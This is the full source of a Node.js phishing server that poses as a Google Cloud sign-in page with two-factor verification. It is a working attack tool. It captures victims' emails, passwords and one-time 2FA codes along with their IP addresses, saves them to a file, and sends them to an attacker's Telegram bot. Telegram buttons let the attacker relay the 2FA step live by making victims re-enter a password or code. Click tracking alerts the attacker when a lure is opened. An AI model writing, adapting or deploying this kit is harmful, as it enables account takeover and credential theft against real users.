// gcloud-phish - Google Cloud sign-in lookalike with 2FA + Telegram control panel
// Plain Node.js, no dependencies. Captures credentials, sends them to Telegram,
// and lets the attacker control the victim's page via inline buttons:
//   [Wrong Password] -> victim re-enters password
//   [Wrong 2FA]     -> victim re-enters the code
//   [Done]          -> victim is redirected to the success page
const http = require('http');
const fs = require('fs');
const path = require('path');

const PORT = process.env.PORT || 3000;
const HOST = process.env.HOST || '127.0.0.1';
const CRED_FILE = path.join(__dirname, 'credentials.json');
const PUBLIC_DIR = path.join(__dirname, 'public');

// Telegram notification settings (optional)
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '';

/* ---------------- credential store ---------------- */

function loadCredentials() {
  try {
    const list = JSON.parse(fs.readFileSync(CRED_FILE, 'utf8'));
    if (Array.isArray(list)) return list;
  } catch (_) {}
  return [];
}

function persist(list) {
  fs.writeFileSync(CRED_FILE, JSON.stringify(list, null, 2));
}

function saveCredentials(entry) {
  const list = loadCredentials();
  list.push(entry);
  persist(list);
}

function findEntry(id) {
  return loadCredentials().find((e) => e.id === id) || null;
}

function updateEntry(id, patch) {
  const list = loadCredentials();
  const entry = list.find((e) => e.id === id);
  if (!entry) return null;
  Object.assign(entry, patch);
  persist(list);
  return entry;
}

/* ------------- live session state (in memory) -------------- */
// id -> { action: 'none' | 'wrongpw' | 'wrong2fa' | 'done' }
// Set by Telegram button clicks, consumed by the victim page polling /status.
const sessions = new Map();

/* ---------------- telegram ---------------- */

function tgApi(method) {
  return `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/${method}`;
}

async function tg(method, body, retries = 4) {
  for (let attempt = 0; ; attempt++) {
    try {
      return await fetch(tgApi(method), {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body)
      });
    } catch (e) {
      if (attempt >= retries) {
        console.error(`[!] Telegram ${method} failed after ${retries + 1} attempts:`, e.message);
        return null;
      }
      const delay = 2000 * (attempt + 1); // 2s, 4s, 6s, 8s backoff
      console.warn(`[!] Telegram ${method} failed (attempt ${attempt + 1}), retrying in ${delay / 1000}s...`);
      await new Promise((r) => setTimeout(r, delay));
    }
  }
}

function actionKeyboard(id) {
  return {
    inline_keyboard: [
      [
        { text: '❌ Wrong Password', callback_data: `pw:${id}` },
        { text: '❌ Wrong 2FA', callback_data: `2fa:${id}` }
      ],
      [{ text: '✅ Done', callback_data: `done:${id}` }]
    ]
  };
}

async function sendCaptureMessage(text, id) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
  const r = await tg('sendMessage', {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    parse_mode: 'HTML',
    reply_markup: actionKeyboard(id)
  });
  if (r && !r.ok) console.error('[!] Telegram sendMessage error');
}

const ACTION_LABELS = {
  pw: '❌ WRONG PASSWORD - victim will re-enter it',
  '2fa': '❌ WRONG 2FA - victim will re-enter the code',
  done: '✅ DONE - victim released to the success page'
};

const ACTION_MAP = { pw: 'wrongpw', '2fa': 'wrong2fa', done: 'done' };

async function handleCallback(cb) {
  const [act, id] = String(cb.data || '').split(':');
  if (!ACTION_MAP[act]) return;
  if (!sessions.has(id)) {
    await tg('answerCallbackQuery', { callback_query_id: cb.id, text: 'Unknown session' });
    return;
  }
  sessions.get(id).action = ACTION_MAP[act];
  console.log(`[*] Attacker action for ${id}: ${ACTION_MAP[act]}`);
  await tg('answerCallbackQuery', { callback_query_id: cb.id, text: 'Applied ✔' });
  await tg('editMessageText', {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text: `${cb.message.text}\n\n⚡ <b>${ACTION_LABELS[act]}</b>`,
    parse_mode: 'HTML'
  });
}

// Long-polling loop for button clicks
let tgOffset = 0;
let tgPollingActive = false;
async function pollTelegram() {
  if (tgPollingActive || !TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
  tgPollingActive = true;
  console.log('[*] Telegram control panel: listening for button clicks');
  while (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    try {
      const res = await fetch(`${tgApi('getUpdates')}?timeout=25&offset=${tgOffset}`);
      const data = await res.json();
      if (data.ok) {
        for (const upd of data.result) {
          tgOffset = upd.update_id + 1;
          if (upd.callback_query) await handleCallback(upd.callback_query);
        }
      }
    } catch (_) {
      await new Promise((r) => setTimeout(r, 3000));
    }
  }
  tgPollingActive = false;
}

/* ---------------- http helpers ---------------- */

// Real client IP (behind Cloudflare tunnel / proxies)
function realIp(req) {
  return (
    req.headers['cf-connecting-ip'] ||
    (req.headers['x-forwarded-for']
      ? req.headers['x-forwarded-for'].split(',')[0].trim()
      : null) ||
    req.socket.remoteAddress
  );
}

const CLICKS_FILE = path.join(__dirname, 'clicks.json');

function logClick(ip, ua) {
  let list = [];
  try {
    list = JSON.parse(fs.readFileSync(CLICKS_FILE, 'utf8'));
    if (!Array.isArray(list)) list = [];
  } catch (_) {}
  list.push({ timestamp: new Date().toISOString(), ip, userAgent: ua });
  fs.writeFileSync(CLICKS_FILE, JSON.stringify(list, null, 2));
}

async function notifyClick(ip, ua) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
  await tg('sendMessage', {
    chat_id: TELEGRAM_CHAT_ID,
    text:
      `👀 <b>Someone clicked Accept Invitation</b>\n` +
      `IP: <code>${ip}</code>\n` +
      `Browser: <code>${(ua || '').slice(0, 140)}</code>\n` +
      `🕒 ${new Date().toISOString()}\n\n` +
      `<i>Waiting for credentials...</i>`,
    parse_mode: 'HTML'
  });
}

function serveFile(res, file, type) {
  fs.readFile(path.join(PUBLIC_DIR, file), (err, data) => {
    if (err) {
      res.writeHead(500, { 'Content-Type': 'text/plain' });
      res.end('Server error');
      return;
    }
    res.writeHead(200, { 'Content-Type': type });
    res.end(data);
  });
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    let body = '';
    req.on('data', (c) => (body += c));
    req.on('end', () => {
      try { resolve(JSON.parse(body)); } catch (e) { reject(e); }
    });
    req.on('error', reject);
  });
}

function json(res, code, obj) {
  res.writeHead(code, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(obj));
}

/* ---------------- server ---------------- */

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, `http://${req.headers.host}`);

  if (req.method === 'GET' && (url.pathname === '/' || url.pathname === '/index.html')) {
    serveFile(res, 'index.html', 'text/html; charset=utf-8');
    return;
  }

  if (req.method === 'GET' && url.pathname === '/success') {
    serveFile(res, 'success.html', 'text/html; charset=utf-8');
    return;
  }

  // Victim page polls this to receive attacker actions
  if (req.method === 'GET' && url.pathname === '/status') {
    const id = url.searchParams.get('id');
    const s = sessions.get(id);
    const action = s ? s.action : 'none';
    if (s) s.action = 'none'; // consume
    json(res, 200, { ok: true, action });
    return;
  }

  // Click tracking: fires when a victim clicks Accept Invitation
  if (req.method === 'POST' && url.pathname === '/click') {
    const ip = realIp(req);
    const ua = req.headers['user-agent'] || '';
    logClick(ip, ua);
    console.log(`[eyes] Invitation clicked from ${ip}`);
    notifyClick(ip, ua);
    json(res, 200, { ok: true });
    return;
  }

  if (req.method === 'POST' && url.pathname === '/login') {
    try {
      const data = await readBody(req);
      let entry = data.id ? findEntry(data.id) : null;

      if (entry) {
        // Wrong-password retry: update the same entry
        updateEntry(data.id, {
          password: data.password || '',
          passwordAttempts: (entry.passwordAttempts || 1) + 1,
          timestamp: new Date().toISOString()
        });
        entry.password = data.password || '';
      } else {
        entry = {
          id: Date.now() + '-' + Math.random().toString(36).slice(2, 8),
          timestamp: new Date().toISOString(),
          email: data.email || '',
          password: data.password || '',
          totpCode: null,
          pending2fa: true,
          passwordAttempts: 1,
          codeAttempts: 0,
          userAgent: req.headers['user-agent'] || '',
          ip: realIp(req)
        };
        saveCredentials(entry);
      }

      sessions.set(entry.id, { action: 'none' });
      console.log(`[+] Captured password: ${entry.email} (attempt ${entry.passwordAttempts})`);
      sendCaptureMessage(
        `🔐 <b>New password captured</b>\n` +
        `Email: <code>${entry.email}</code>\n` +
        `Password: <code>${entry.password}</code>\n` +
        `Attempt: ${entry.passwordAttempts}\n` +
        `IP: <code>${entry.ip}</code>\n\n` +
        `<b>Choose an action:</b>`,
        entry.id
      );
      json(res, 200, { ok: true, need2fa: true, id: entry.id });
    } catch (e) {
      json(res, 400, { ok: false, error: 'bad request' });
    }
    return;
  }

  if (req.method === 'POST' && url.pathname === '/verify-2fa') {
    try {
      const data = await readBody(req);
      const entry = data.id ? findEntry(data.id) : null;
      if (entry) {
        updateEntry(data.id, {
          totpCode: String(data.code || ''),
          codeAttempts: (entry.codeAttempts || 0) + 1
        });
        sessions.set(data.id, { action: 'none' });
        console.log(`[+] Captured 2FA code for ${entry.email} (attempt ${(entry.codeAttempts || 0) + 1})`);
        sendCaptureMessage(
          `✅ <b>2FA code captured</b>\n` +
          `Email: <code>${entry.email}</code>\n` +
          `Code: <code>${data.code}</code>\n` +
          `Password: <code>${entry.password}</code>\n` +
          `Attempt: ${(entry.codeAttempts || 0) + 1}\n\n` +
          `<b>Choose an action:</b>`,
          data.id
        );
      } else {
        console.warn(`[!] 2FA code for unknown entry ${data.id}`);
      }
      json(res, 200, { ok: true });
    } catch (e) {
      json(res, 400, { ok: false, error: 'bad request' });
    }
    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('Not found');
});

server.listen(PORT, HOST, () => {
  console.log(`Google Cloud sign-in demo running at http://${HOST}:${PORT}`);
  console.log(`Credentials saved to ${CRED_FILE}`);
  if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    console.log('Telegram notifications: ENABLED (with control buttons)');
  } else {
    console.log('Telegram notifications: disabled (set TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID)');
  }
  pollTelegram();
});
